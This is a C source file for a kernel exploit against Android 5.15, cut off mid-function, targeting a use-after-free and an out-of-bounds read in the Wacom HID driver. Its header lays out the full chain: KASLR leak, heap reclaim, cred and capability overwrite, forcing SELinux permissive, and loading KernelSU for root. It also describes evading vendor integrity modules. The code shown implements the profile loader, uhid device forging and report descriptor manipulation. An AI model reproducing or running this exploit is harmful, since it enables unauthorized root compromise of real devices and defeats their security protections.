/*
 * CVE-2026-99491 - HID wacom: dangling sibling touch_input UAF -> controlled call
 * Target : aarch64 Android, kernel 5.15 (uhid write ABI, shell domain)
 * Kernel : drivers/hid/wacom_sys.c as of 5.15.178 (upstream fix
 *          ef32877368a7 / 1178927ffa54 not applied)
 * SELinux: Enforcing (uhid write + evdev read + tracefs allowed for shell)
 * Patches: absent (shared->touch_input never cleared on sibling removal)
 * Mitig. : CFI_CLANG=y (classic CFI), KASLR on (slide leaked here), SMEP/SMAP on
 * Status : EXP - temporary KernelSU root (su -c id -> uid 0, u:r:ksu:s0)
 *
 * Chain
 * -----
 * 1. KASLR: a uhid device's descriptor carries a forged ToolSerial usage
 *    array (wacom_wac_pen_serial_enforce OOB read, CVE-2026-98499), so an
 *    INPUT2 report reads 32 bits at uhid + 88 + 4*index and delivers them
 *    as EV_MSC/MSC_SERIAL on the evdev node.  The profile-provided index
 *    (UHID_WORKER_IDX) gives worker.func (uhid_device_add_worker.cfi_jt)
 *    -> slide.
 * 2. Cred discovery: the shell is in readtracefs and may write the
 *    kmem/rss_stat trigger, which enables kmem_cache_alloc/kmalloc.  A
 *    child is forked with an exec handshake; its post-exec committed cred
 *    (profile cred size, prepare_creds call-site low21) and the
 *    lsm_cred_alloc blob appear as pairs in the per-CPU raw ring.
 * 3. Write primitive: the 99491 UAF frees the sibling touch input_dev
 *    (kmalloc-2k); the pad's MUTE_DEVICE report still calls input_event()
 *    on it.  Reclaiming the slot with an skb payload yields a fake
 *    input_dev whose vals pointer is arbitrary; input_handle_event()
 *    stores a fixed 8-byte input_value there with no indirect call (so
 *    classic CFI never runs):
 *      - switch word 05 00 0e 00 00 00 00 00  {EV_SW, SW_MUTE_DEVICE, 0}
 *      - SYN word: leave sw[] clear so the switch event is dropped and
 *        input_sync's EV_SYN/SYN_REPORT appends input_value(0,0,0) --
 *        eight clean zero bytes.
 * 4. Credential patch: the euid oracle writes cred->sgid (euid=0,
 *    sgid=0x000e0005) and the child reports geteuid() through the status
 *    pipe; the live cred is the first hit.  uid/euid become 0x000e0005 and
 *    gid/egid 0 (non-zero so vr.ko stays quiet, equal so execve is not a
 *    secureexec), then every cap set gets 0xe00050005 (CHOWN,
 *    DAC_READ_SEARCH, SYS_MODULE, SYS_CHROOT, MAC_ADMIN, SYSLOG,
 *    WAKE_ALARM) from two overlapping stores at off and off+2, verified
 *    from the child's /proc/self/status.
 * 5. Permissive window without touching selinux_state: the SYN zero
 *    word sets fsuid=fsgid=0, so the child opens the root-owned 0644
 *    selinuxfs enforce file through the owner DAC bits (no
 *    CAP_DAC_OVERRIDE, whose capability-class check denies shell).  Its
 *    denied write allocates a 72-byte struct avc_node; the tracefs kmem
 *    trace identifies it by the profile's AVC_SITE_LOW21.  The switch word
 *    at node+AVC_FLAGS sets AVD_FLAGS_PERMISSIVE (avd.flags bit 0),
 *    so avc_denied() returns 0 for the cached decision and the child's
 *    own setenforce write is allowed.  selinux_state and the adjacent
 *    sel_netport_hash are never written: an 8-byte store there would
 *    corrupt that list and panic a later port-255 bind.
 * 6. KernelSU bootstrap: the parent stages the installed manager's
 *    libksud.so at /data/local/tmp/ksud-late and rewrites its
 *    kptr_restrict path constant to a pre-created world-writable file;
 *    the child execs "ksud late-load --kmi android13-5.15 --allow-shell"
 *    in the permissive window, and ksud extracts the KMI module embedded
 *    in its own binary and resolves symbols from /proc/kallsyms.  A
 *    watchdog restores Enforcing once /proc/modules shows kernelsu, and
 *    su -c id then returns uid 0 in u:r:ksu:s0.
 *
 * Every target is reached through the direct vals pointer, so the old
 * anchor search and the 24-byte evdev record chain are not needed.
 *
 * Field offsets below document the upstream 5.15 layout used as the
 * reference profile; the binary itself reads the running kernel's values
 * from the CVE99491_PROFILE file (uhid_device, input_dev, cred, avc_node).
 * uhid_device: input_buf@80 (size@84, data@86), waitq@4464,
 *   qlock@4488, head@4492, tail@4493, outq@4496, worker@9216.
 * input_dev: evbit@40, swbit@200, sw@464, num_vals@1520, max_vals@1524,
 *   vals@1528.
 * cred: usage@0, uid@4, gid@8, suid@0xc, sgid@0x10, euid@0x14, egid@0x18,
 *   fsuid@0x1c, fsgid@0x20, securebits@0x24, cap_inheritable@0x28,
 *   cap_permitted@0x30, cap_effective@0x38, cap_bset@0x40,
 *   cap_ambient@0x48, security@0x78.
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/input.h>
#include <linux/uhid.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/fsuid.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#ifndef PR_CAPBSET_READ
#define PR_CAPBSET_READ 23
#endif
#ifndef PR_CAP_AMBIENT
#define PR_CAP_AMBIENT 47
#endif
#ifndef PR_CAP_AMBIENT_IS_SET
#define PR_CAP_AMBIENT_IS_SET 1
#endif

#include "ksu_boot.h"

/* Runtime kernel profile.  The same binary is used for every kernel build:
 * the app writes the constants for the running kernel to a file and passes
 * its path in CVE99491_PROFILE.  A missing or malformed profile aborts before
 * any kernel memory is touched. */
struct cve_cfg {
    char release[96];
    char vermagic[160];                 /* exact firmware vermagic, optional */
    unsigned long long uhid_worker;
    unsigned long long evdev_events;
    unsigned long long evdev_events_jt;
    unsigned long long selinux_blob_sizes;
    unsigned long long selinux_state;
    unsigned long long kptr_restrict;
    unsigned long long cred_site_low21;
    unsigned long long blob_site_low21;
    unsigned long long avc_site_low21;
    unsigned long long cred_size;
    unsigned long long cred_uid;
    unsigned long long cred_euid;
    unsigned long long cred_sgid;
    unsigned long long cred_fsuid;
    unsigned long long cred_cap_inheritable;
    unsigned long long cred_cap_permitted;
    unsigned long long cred_cap_effective;
    unsigned long long cred_cap_bset;
    unsigned long long cred_cap_ambient;
    unsigned long long input_evbit;
    unsigned long long input_swbit;
    unsigned long long input_sw;
    unsigned long long input_event;
    unsigned long long input_grab;
    unsigned long long input_num_vals;
    unsigned long long input_max_vals;
    unsigned long long input_vals;
    unsigned long long uhid_waitq;
    unsigned long long uhid_worker_index;
    unsigned long long avc_node_size;
    unsigned long long avc_flags;
    unsigned long long blob_req_min;
    unsigned long long blob_req_max;
    unsigned long long page_size;
    unsigned long long site_low_mask;
    /* Optional vr.ko stage; 0 disables it so older profiles still load. */
    unsigned long long vr_tracepoint;   /* static __tracepoint_sys_exit addr */
    unsigned long long vr_funcs_off;    /* offsetof(struct tracepoint, funcs) */
    unsigned long long vr_detect_off;   /* offset of vr's detect() in .text */
    unsigned long long vr_cred_off;     /* offset of vr's cred deep check */
    /* Optional: offsetof(struct module, core_layout.base).  Non-zero lets
     * vrpatch find vr itself via find_module(), so the userspace side never
     * reads /proc/modules and does not depend on kptr_restrict. */
    unsigned long long module_core_base_off;
    /* Optional: hooks_defend offsets of the stores that restore
     * kptr_restrict, plus the expected instruction pairs used as a
     * fingerprint.  Non-zero offsets enable the hdpatch stage. */
    unsigned long long hd_store_off;
    unsigned long long hd_off2;
    unsigned long long hd_off3;
    unsigned long long hd_expect0;
    unsigned long long hd_expect1;
    unsigned long long hd_expect20;
    unsigned long long hd_expect21;
    unsigned long long hd_expect30;
    unsigned long long hd_expect31;
    /* Optional vendor module-load gate (IQOO Neo9 PD2338).  The three
     * addresses are link-time; a profile without them keeps the stage off. */
    unsigned long long kprobe_table;      /* kprobe_table[64] */
    unsigned long long load_module;       /* address the vendor kprobe watches */
    unsigned long long module_notify_list;/* BLOCKING_NOTIFIER_HEAD */
    unsigned long long kprobe_hash_bits;  /* KPROBE_HASH_BITS, default 6 */
    unsigned long long notify_zero_off;   /* notifier slot offset, default 0x40 */
};

#define CFG_KEY_COUNT 36
static struct cve_cfg cfg;
static unsigned long long cfg_seen;

/* Full profile symbol table ("syms" group): every global symbol of the
 * target image.  It serves both vrpatch/hdpatch relink and the embedded-ko
 * fallback, so the profile has a single non-duplicated symbol table.
 * Addresses are link-time; the relinker adds the leaked KASLR slide.
 * A full-image profile carries ~35k entries, so the table grows on demand
 * and is searched through a sorted array. */
#define CFG_SYM_MAX 262144
static int cfg_u64(const char *text, unsigned long long *out);
struct cfg_sym_entry {
    char name[96];   /* longest global symbol in the OS7 image is 81 */
    unsigned long long addr;
};
static struct cfg_sym_entry *cfg_syms;
static int cfg_sym_count, cfg_sym_cap, cfg_syms_sorted;

static int cfg_sym_cmp(const void *a, const void *b) {
    return strcmp(((const struct cfg_sym_entry *)a)->name,
                  ((const struct cfg_sym_entry *)b)->name);
}

static void cfg_syms_prepare(void) {
    if (cfg_sym_count && !cfg_syms_sorted) {
        if (cfg_sym_count > 1)
            qsort(cfg_syms, cfg_sym_count, sizeof cfg_syms[0], cfg_sym_cmp);
        cfg_syms_sorted = 1;
    }
}

int cve_cfg_lookup_sym(const char *name, unsigned long long *addr) {
    struct cfg_sym_entry key, *hit;

    if (!cfg_sym_count || !name)
        return 0;
    cfg_syms_prepare();
    snprintf(key.name, sizeof key.name, "%s", name);
    hit = bsearch(&key, cfg_syms, cfg_sym_count, sizeof cfg_syms[0],
                  cfg_sym_cmp);
    if (!hit)
        return 0;
    *addr = hit->addr;
    return 1;
}

static int cfg_sym_add(const char *name, const char *value) {
    unsigned long long number;
    struct cfg_sym_entry *grown;

    if (!*name || strlen(name) >= sizeof cfg_syms[0].name)
        return 0;
    if (cfg_u64(value, &number) != 0)
        return -1;
    if (cfg_sym_count == cfg_sym_cap) {
        int cap = cfg_sym_cap ? cfg_sym_cap * 2 : 65536;

        if (cap > CFG_SYM_MAX)
            cap = CFG_SYM_MAX;
        if (cap <= cfg_sym_cap)
            return 0;   /* table full: the kallsyms fallback covers it */
        grown = realloc(cfg_syms, (size_t)cap * sizeof cfg_syms[0]);
        if (!grown)
            return 0;
        cfg_syms = grown;
        cfg_sym_cap = cap;
    }
    snprintf(cfg_syms[cfg_sym_count].name, sizeof cfg_syms[0].name, "%s", name);
    cfg_syms[cfg_sym_count].addr = number;
    cfg_sym_count++;
    cfg_syms_sorted = 0;
    return 0;
}

static const char *const cfg_key_names[CFG_KEY_COUNT] = {
    "release",
    "uhid_worker", "evdev_events", "evdev_events_jt",
    "selinux_blob_sizes", "selinux_state", "kptr_restrict",
    "cred_site_low21", "blob_site_low21", "avc_site_low21",
    "cred_size", "cred_uid", "cred_euid", "cred_sgid", "cred_fsuid",
    "cred_cap_inheritable", "cred_cap_permitted", "cred_cap_effective",
    "cred_cap_bset", "cred_cap_ambient",
    "input_evbit", "input_swbit", "input_sw", "input_event", "input_grab",
    "input_num_vals", "input_max_vals", "input_vals",
    "uhid_waitq", "uhid_worker_index",
    "avc_node_size", "avc_flags", "blob_req_min", "blob_req_max",
    "page_size", "site_low_mask",
};

static char *cfg_trim(char *s) {
    char *end;

    while (*s == ' ' || *s == '\t')
        s++;
    end = s + strlen(s);
    while (end > s && (end[-1] == ' ' || end[-1] == '\t' ||
                       end[-1] == '\r' || end[-1] == '\n'))
        *--end = 0;
    return s;
}

static int cfg_u64(const char *text, unsigned long long *out) {
    char *end = NULL;
    unsigned long long value;

    errno = 0;
    value = strtoull(text, &end, 0);
    if (errno || end == text)
        return -1;
    if (*cfg_trim(end))
        return -1;
    *out = value;
    return 0;
}

static int cfg_set(const char *key, const char *value) {
    unsigned long long number;

    if (!strcmp(key, "release")) {
        if (!*value || strlen(value) >= sizeof cfg.release)
            return -1;
        snprintf(cfg.release, sizeof cfg.release, "%s", value);
        cfg_seen |= 1ULL << 0;
        return 0;
    }
#define CFG_NUM(name, field, bit) \
    if (!strcmp(key, name)) { \
        if (cfg_u64(value, &number)) \
            return -1; \
        cfg.field = number; \
        cfg_seen |= 1ULL << (bit); \
        return 0; \
    }
    CFG_NUM("uhid_worker", uhid_worker, 1)
    CFG_NUM("evdev_events", evdev_events, 2)
    CFG_NUM("evdev_events_jt", evdev_events_jt, 3)
    CFG_NUM("selinux_blob_sizes", selinux_blob_sizes, 4)
    CFG_NUM("selinux_state", selinux_state, 5)
    CFG_NUM("kptr_restrict", kptr_restrict, 6)
    CFG_NUM("cred_site_low21", cred_site_low21, 7)
    CFG_NUM("blob_site_low21", blob_site_low21, 8)
    CFG_NUM("avc_site_low21", avc_site_low21, 9)
    CFG_NUM("cred_size", cred_size, 10)
    CFG_NUM("cred_uid", cred_uid, 11)
    CFG_NUM("cred_euid", cred_euid, 12)
    CFG_NUM("cred_sgid", cred_sgid, 13)
    CFG_NUM("cred_fsuid", cred_fsuid, 14)
    CFG_NUM("cred_cap_inheritable", cred_cap_inheritable, 15)
    CFG_NUM("cred_cap_permitted", cred_cap_permitted, 16)
    CFG_NUM("cred_cap_effective", cred_cap_effective, 17)
    CFG_NUM("cred_cap_bset", cred_cap_bset, 18)
    CFG_NUM("cred_cap_ambient", cred_cap_ambient, 19)
    CFG_NUM("input_evbit", input_evbit, 20)
    CFG_NUM("input_swbit", input_swbit, 21)
    CFG_NUM("input_sw", input_sw, 22)
    CFG_NUM("input_event", input_event, 23)
    CFG_NUM("input_grab", input_grab, 24)
    CFG_NUM("input_num_vals", input_num_vals, 25)
    CFG_NUM("input_max_vals", input_max_vals, 26)
    CFG_NUM("input_vals", input_vals, 27)
    CFG_NUM("uhid_waitq", uhid_waitq, 28)
    CFG_NUM("uhid_worker_index", uhid_worker_index, 29)
    CFG_NUM("avc_node_size", avc_node_size, 30)
    CFG_NUM("avc_flags", avc_flags, 31)
    CFG_NUM("blob_req_min", blob_req_min, 32)
    CFG_NUM("blob_req_max", blob_req_max, 33)
    CFG_NUM("page_size", page_size, 34)
    CFG_NUM("site_low_mask", site_low_mask, 35)
    /* Bits 36..38 are optional: they are not part of CFG_KEY_COUNT, so a
     * profile that predates the vr stage still satisfies the required mask. */
    CFG_NUM("vr_tracepoint", vr_tracepoint, 36)
    CFG_NUM("vr_funcs_off", vr_funcs_off, 37)
    CFG_NUM("vr_detect_off", vr_detect_off, 38)
    CFG_NUM("kprobe_table", kprobe_table, 39)
    CFG_NUM("load_module", load_module, 40)
    CFG_NUM("module_notify_list", module_notify_list, 41)
    CFG_NUM("kprobe_hash_bits", kprobe_hash_bits, 42)
    CFG_NUM("notify_zero_off", notify_zero_off, 43)
    CFG_NUM("module_core_base_off", module_core_base_off, 44)
    CFG_NUM("hd_store_off", hd_store_off, 45)
    CFG_NUM("hd_off2", hd_off2, 46)
    CFG_NUM("hd_off3", hd_off3, 47)
    CFG_NUM("hd_expect0", hd_expect0, 48)
    CFG_NUM("hd_expect1", hd_expect1, 49)
    CFG_NUM("hd_expect20", hd_expect20, 50)
    CFG_NUM("hd_expect21", hd_expect21, 51)
    CFG_NUM("hd_expect30", hd_expect30, 52)
    CFG_NUM("hd_expect31", hd_expect31, 53)
    CFG_NUM("vr_cred_off", vr_cred_off, 54)
#undef CFG_NUM
    /* Unknown keys are ignored so newer profiles stay readable. */
    return 0;
}

/* One key/value pair from the grouped profile ("kernel.release").
 * Group prefixes are stripped so the per-key handling stays flat. */
static int cfg_store(const char *key, const char *value) {
    static const char *const groups[] = {
        "kernel.", "exploit.", "structs.", "vr.", "gate.", "hd.",
    };
    size_t i;

    /* Top-level "syms.<name>" is the single profile symbol table, used by
     * both vrpatch/hdpatch relink and the embedded-ko fallback. */
    if (!strncmp(key, "syms.", 5))
        return cfg_sym_add(key + 5, value);
    for (i = 0; i < sizeof groups / sizeof groups[0]; i++) {
        size_t n = strlen(groups[i]);

        if (!strncmp(key, groups[i], n)) {
            key += n;
            break;
        }
    }
    if (!strcmp(key, "vermagic")) {
        snprintf(cfg.vermagic, sizeof cfg.vermagic, "%s", value);
        return 0;
    }
    return cfg_set(key, value);
}

/* Minimal reader for the profile object: one level of grouping
 * ({"group": {"key": "value"}}) plus the flat "syms.<name>" table, every
 * leaf value a string. */
struct cfg_json {
    FILE *file;
    int c;
};

static void cfg_json_advance(struct cfg_json *r) { r->c = fgetc(r->file); }

static void cfg_json_skip_ws(struct cfg_json *r) {
    while (r->c == ' ' || r->c == '\t' || r->c == '\n' || r->c == '\r')
        cfg_json_advance(r);
}

static int cfg_json_string(struct cfg_json *r, char *out, size_t cap) {
    size_t n = 0;

    if (r->c != '"')
        return -1;
    while (cfg_json_advance(r), r->c != EOF && r->c != '"') {
        if (n + 1 >= cap)
            return -1;
        out[n++] = (char)r->c;
    }
    if (r->c != '"')
        return -1;
    out[n] = 0;
    cfg_json_advance(r);
    return 0;
}

/* Skips one nested object (balanced braces, string aware).  Structured
 * members are ignored so a profile can carry data for another engine
 * (the `ek99235` group) without breaking this reader. */
static int cfg_json_skip_object(struct cfg_json *r) {
    int depth = 0;

    while (r->c != EOF) {
        if (r->c == '"') {
            cfg_json_advance(r);
            while (r->c != EOF && r->c != '"') {
                if (r->c == '\\') {
                    cfg_json_advance(r);
                    if (r->c == EOF)
                        return -1;
                }
                cfg_json_advance(r);
            }
            if (r->c == EOF)
                return -1;
            cfg_json_advance(r);
            continue;
        }
        if (r->c == '{') {
            depth++;
            cfg_json_advance(r);
            continue;
        }
        if (r->c == '}') {
            depth--;
            cfg_json_advance(r);
            if (depth == 0)
                return 0;
            if (depth < 0)
                return -1;
            continue;
        }
        cfg_json_advance(r);
    }
    return -1;
}

static int cfg_load(const char *path) {
    struct cfg_json r;
    char key[64];
    char member[128];
    char full[160];
    char value[2048];
    unsigned long long missing = 0;
    int i;

    r.file = fopen(path, "re");
    if (!r.file) {
        fprintf(stderr, "[-] cannot open profile %s: %s\n", path, strerror(errno));
        return -1;
    }
    cfg_json_advance(&r);
    cfg_json_skip_ws(&r);
    if (r.c != '{')
        goto malformed;
    cfg_json_advance(&r);
    for (;;) {
        cfg_json_skip_ws(&r);
        if (r.c == '}') {
            cfg_json_advance(&r);
            break;
        }
        if (cfg_json_string(&r, key, sizeof key) != 0)
            goto malformed;
        cfg_json_skip_ws(&r);
        if (r.c != ':')
            goto malformed;
        cfg_json_advance(&r);
        cfg_json_skip_ws(&r);
        if (r.c == '{') {
            /* One level of grouping: {"kernel": {"release": ...}} */
            cfg_json_advance(&r);
            for (;;) {
                cfg_json_skip_ws(&r);
                if (r.c == '}') {
                    cfg_json_advance(&r);
                    break;
                }
                if (cfg_json_string(&r, member, sizeof member) != 0)
                    goto malformed;
                cfg_json_skip_ws(&r);
                if (r.c != ':')
                    goto malformed;
                cfg_json_advance(&r);
                cfg_json_skip_ws(&r);
                if (r.c == '{') {
                    /* Nested member: another engine's data, ignored here. */
                    if (cfg_json_skip_object(&r) != 0)
                        goto malformed;
                } else {
                    if (cfg_json_string(&r, value, sizeof value) != 0)
                        goto malformed;
                    snprintf(full, sizeof full, "%s.%s", key, member);
                    if (cfg_store(full, value) != 0) {
                        fprintf(stderr, "[-] invalid value for %s: %s\n",
                                full, value);
                        fclose(r.file);
                        return -1;
                    }
                }
                cfg_json_skip_ws(&r);
                if (r.c == ',') {
                    cfg_json_advance(&r);
                    continue;
                }
                if (r.c == '}') {
                    cfg_json_advance(&r);
                    break;
                }
                goto malformed;
            }
        } else {
            /* Top-level metadata such as {"schema": "1"} is skipped instead of
             * rejected, so a newer header never breaks this reader. */
            if (cfg_json_string(&r, value, sizeof value) != 0)
                goto malformed;
        }
        cfg_json_skip_ws(&r);
        if (r.c == ',') {
            cfg_json_advance(&r);
            continue;
        }
        if (r.c == '}') {
            cfg_json_advance(&r);
            break;
        }
        goto malformed;
    }
    fclose(r.file);

    for (i = 0; i < CFG_KEY_COUNT; i++)
        if (!(cfg_seen & (1ULL << i)))
            missing |= 1ULL << i;
    if (missing) {
        fprintf(stderr, "[-] profile is missing:");
        for (i = 0; i < CFG_KEY_COUNT; i++)
            if (missing & (1ULL << i))
                fprintf(stderr, " %s", cfg_key_names[i]);
        fputc('\n', stderr);
        return -1;
    }
    if (!cfg.page_size || (cfg.page_size & (cfg.page_size - 1)) ||
        !cfg.site_low_mask || !cfg.cred_size) {
        fprintf(stderr, "[-] profile has invalid page_size/site_low_mask/cred_size\n");
        return -1;
    }
    return 0;

malformed:
    fprintf(stderr, "[-] profile %s is not a flat JSON object\n", path);
    fclose(r.file);
    return -1;
}

static int cfg_verify_release(void) {
    struct utsname uts;

    /* /proc/sys/kernel/osrelease is not readable from the shell domain on
     * some ROMs; uname(2) always is. */
    if (uname(&uts) != 0) {
        fprintf(stderr, "[-] uname failed: %s\n", strerror(errno));
        return -1;
    }
    if (strcmp(uts.release, cfg.release)) {
        fprintf(stderr, "[-] profile is for %s, running %s\n",
                cfg.release, uts.release);
        return -1;
    }
    return 0;
}

#define SYM_UHID_WORKER         (cfg.uhid_worker)
#define SYM_EVDEV_EVENTS        (cfg.evdev_events)
#define SYM_EVDEV_EVENTS_JT     (cfg.evdev_events_jt)
#define SYM_SELINUX_BLOB_SIZES  (cfg.selinux_blob_sizes)
#define SYM_SELINUX_STATE       (cfg.selinux_state)
#define SYM_KPTR_RESTRICT       (cfg.kptr_restrict)
#define UHID_WAITQ_SELF         (cfg.uhid_waitq + 8ULL)
#define UHID_WORKER_IDX         ((int)cfg.uhid_worker_index)
#define DEV_EVBIT               ((size_t)cfg.input_evbit)
#define DEV_SWBIT               ((size_t)cfg.input_swbit)
#define DEV_SW                  ((size_t)cfg.input_sw)
#define DEV_EVENT               ((size_t)cfg.input_event)
#define DEV_GRAB                ((size_t)cfg.input_grab)
#define DEV_NUM_VALS            ((size_t)cfg.input_num_vals)
#define DEV_MAX_VALS            ((size_t)cfg.input_max_vals)
#define DEV_VALS                ((size_t)cfg.input_vals)
#define CRED_REQ                (cfg.cred_size)
#define CRED_UID                (cfg.cred_uid)
#define CRED_EUID               (cfg.cred_euid)
#define CRED_SGID               (cfg.cred_sgid)
#define CRED_FSUID              (cfg.cred_fsuid)
#define CRED_CAP_INHERITABLE    (cfg.cred_cap_inheritable)
#define CRED_CAP_PERMITTED      (cfg.cred_cap_permitted)
#define CRED_CAP_EFFECTIVE      (cfg.cred_cap_effective)
#define CRED_CAP_BSET           (cfg.cred_cap_bset)
#define CRED_CAP_AMBIENT        (cfg.cred_cap_ambient)
#define CRED_SITE_LOW21         (cfg.cred_site_low21)
#define BLOB_SITE_LOW21         (cfg.blob_site_low21)
#define AVC_SITE_LOW21          (cfg.avc_site_low21)
#define AVC_NODE_SIZE           (cfg.avc_node_size)
#define AVC_FLAGS               ((size_t)cfg.avc_flags)
#define BLOB_REQ_MIN            (cfg.blob_req_min)
#define BLOB_REQ_MAX            (cfg.blob_req_max)
#define TRACE_PAGE_SIZE         ((size_t)cfg.page_size)
#define SITE_LOW_MASK           (cfg.site_low_mask)

#define WACOM_VID 0x056a
#define PHYS_COMMON "uhidpair/99"
#define NAME_TOUCH "wacom-pair-touch"
#define NAME_PAD   "wacom-pair-pad"
#define NAME_ANCHOR "wacom-anchor"

/* stage 2: cred leak through the kmem tracepoint.  The trace ring layout is
 * page-based, so the page size is a kernel constant and comes from the
 * profile as well. */
#define TR_PATH "/sys/kernel/tracing"
#define TRACE_BUF_BYTES (16UL << 20)

/* The record that lands on A->waitq.head.next is the EV_SW event written
 * by the kernel: struct input_event { sec, usec, type=EV_SW, code=SW_MUTE_DEVICE,
 * value }.  Its low 32 bits are (code << 16) | type = 0x000e0005. */

/* Heap-grooming parameters, not derived from the kernel image. */
#define SPRAY_LEN 1664UL
#define SPRAY_PAIRS 24

static long now_ms(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000LL + ts.tv_nsec / 1000000;
}

/* Temporary bring-up aid for the KASLR anchor path.  Keep it opt-in so the
 * normal payload log stays unchanged. */
static int cve_dbg(void) {
    static int v = -1;

    if (v < 0)
        v = getenv("CVE99491_DEBUG") != NULL;
    return v;
}

/* 5.10 queues an InRange report until a following out-of-range report
 * flushes the queue.  5.15 emits the serial immediately, so keep the extra
 * report behind a switch until the 5.10 path is validated. */
static int leak_flush_enabled(void) {
    static int v = -1;

    if (v < 0) {
        const char *e = getenv("CVE99491_LEAK_FLUSH");

        if (e)
            v = atoi(e) != 0;
        else
            v = !strncmp(cfg.release, "5.10.", 5);
    }
    return v;
}

static int uhid_open(void) {
    int fd = open("/dev/uhid", O_RDWR | O_CLOEXEC | O_NONBLOCK);
    if (fd < 0) perror("open /dev/uhid");
    return fd;
}

static int uhid_create(int fd, const char *name, const char *phys,
                       unsigned pid, const unsigned char *rdesc, size_t rlen) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_CREATE2;
    strncpy((char *)ev.u.create2.name, name, sizeof(ev.u.create2.name) - 1);
    if (phys)
        strncpy((char *)ev.u.create2.phys, phys, sizeof(ev.u.create2.phys) - 1);
    strncpy((char *)ev.u.create2.uniq, name, sizeof(ev.u.create2.uniq) - 1);
    memcpy(ev.u.create2.rd_data, rdesc, rlen);
    ev.u.create2.rd_size = rlen;
    ev.u.create2.bus = BUS_USB;
    ev.u.create2.vendor = WACOM_VID;
    ev.u.create2.product = pid;
    if (write(fd, &ev, sizeof(ev)) < 0) {
        perror("UHID_CREATE2");
        return -1;
    }
    return 0;
}

static int uhid_destroy(int fd) {
    struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_DESTROY;
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

/* Full-event INPUT2 write for the anchor: report id 1, InRange at data[1],
 * and the 4096-byte payload (fake structures live at fixed data offsets). */
static int uhid_input2(int fd, const unsigned char *payload, int inrange) {
    static struct uhid_event ev;
    ssize_t n;

    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = 6;
    if (payload)
        memcpy(ev.u.input2.data, payload, sizeof(ev.u.input2.data));
    ev.u.input2.data[0] = 0x01;           /* report id 1 */
    ev.u.input2.data[1] = inrange ? 1 : 0;/* InRange */
    n = write(fd, &ev, sizeof(ev));
    if (cve_dbg())
        fprintf(stderr, "[dbg] uhid_input2 fd=%d n=%zd errno=%d\n",
                fd, n, errno);
    return n < 0 ? -1 : 0;
}

/* Raw INPUT2 write with an explicit report payload (pad trigger). */
static int uhid_input_raw(int fd, const unsigned char *data, size_t n) {
    static struct uhid_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.type = UHID_INPUT2;
    ev.u.input2.size = n;
    memcpy(ev.u.input2.data, data, n);
    return write(fd, &ev, sizeof(ev)) < 0 ? -1 : 0;
}

static int pump_until_start(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(5000);
            continue;
        }
        if (n <= 0)
            continue;
        if (ev.type == UHID_START)
            return 1;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return 0;
}

/* Wait until the uhid queue drains (two consecutive EAGAIN reads). */
static int pump_drain(int fd, long deadline_ms) {
    struct uhid_event ev, rep;
    int idle = 0;
    while (now_ms() < deadline_ms) {
        ssize_t n = read(fd, &ev, sizeof(ev));
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            if (++idle >= 2)
                return 0;
            usleep(10000);
            continue;
        }
        idle = 0;
        if (n <= 0)
            continue;
        if (ev.type == UHID_GET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_GET_REPORT_REPLY;
            rep.u.get_report_reply.id = ev.u.get_report.id;
            write(fd, &rep, sizeof(rep));
        } else if (ev.type == UHID_SET_REPORT) {
            memset(&rep, 0, sizeof(rep));
            rep.type = UHID_SET_REPORT_REPLY;
            rep.u.set_report_reply.id = ev.u.set_report.id;
            write(fd, &rep, sizeof(rep));
        }
    }
    return -1;
}

/* Descriptor: Digitizer/Pen with ToolSerial usage at array index `index`.
 * The 32-bit field reads uhid_device + 88 + 4*index in
 * wacom_wac_pen_serial_enforce(). */
static size_t gen_rdesc(unsigned index, unsigned char *out) {
    static const unsigned char tpl[] = {
        0x05, 0x0d, 0x09, 0x02, 0xa1, 0x01,
        0x05, 0x0d, 0x09, 0x20, 0xa1, 0x00,
        0x85, 0x01,
        0x05, 0x0d, 0x09, 0x32, 0x15, 0x00, 0x25, 0x01,
        0x75, 0x08, 0x95, 0x01, 0x81, 0x02,
        0x05, 0x0d, 0x1a, 0x00, 0x01,
        0x2a, 0x00, 0x00,           /* Usage Maximum (patched) */
        0x09, 0x5b,
        0x15, 0x00, 0x27, 0xff, 0xff, 0xff, 0x7f,
        0x75, 0x20, 0x95, 0x01, 0x81, 0x02,
        0xc0, 0xc0
    };
    unsigned usage_max = 0x0100 + index - 1;
    memcpy(out, tpl, sizeof(tpl));
    for (size_t i = 0; i + 2 < sizeof(tpl); i++) {
        if (out[i] == 0x2a && out[i + 3] == 0x09 && out[i + 4] == 0x5b) {
            out[i + 1] = usage_max & 0xff;
            out[i + 2] = usage_max >> 8;
            break;
        }
    }
    return sizeof(tpl);
}

/* --- evdev node discovery ------------------------------------------- */

/* Dynamic uhid devices can push the evdev minor high (event256+ was seen)
 * and a run may leave nodes behind, so keep room for the whole set. */
#define MAXEV 256
static int list_events(char names[MAXEV][16]) {
    DIR *d = opendir("/dev/input");
    int n = 0;
    struct dirent *e;
    if (!d)
        return 0;
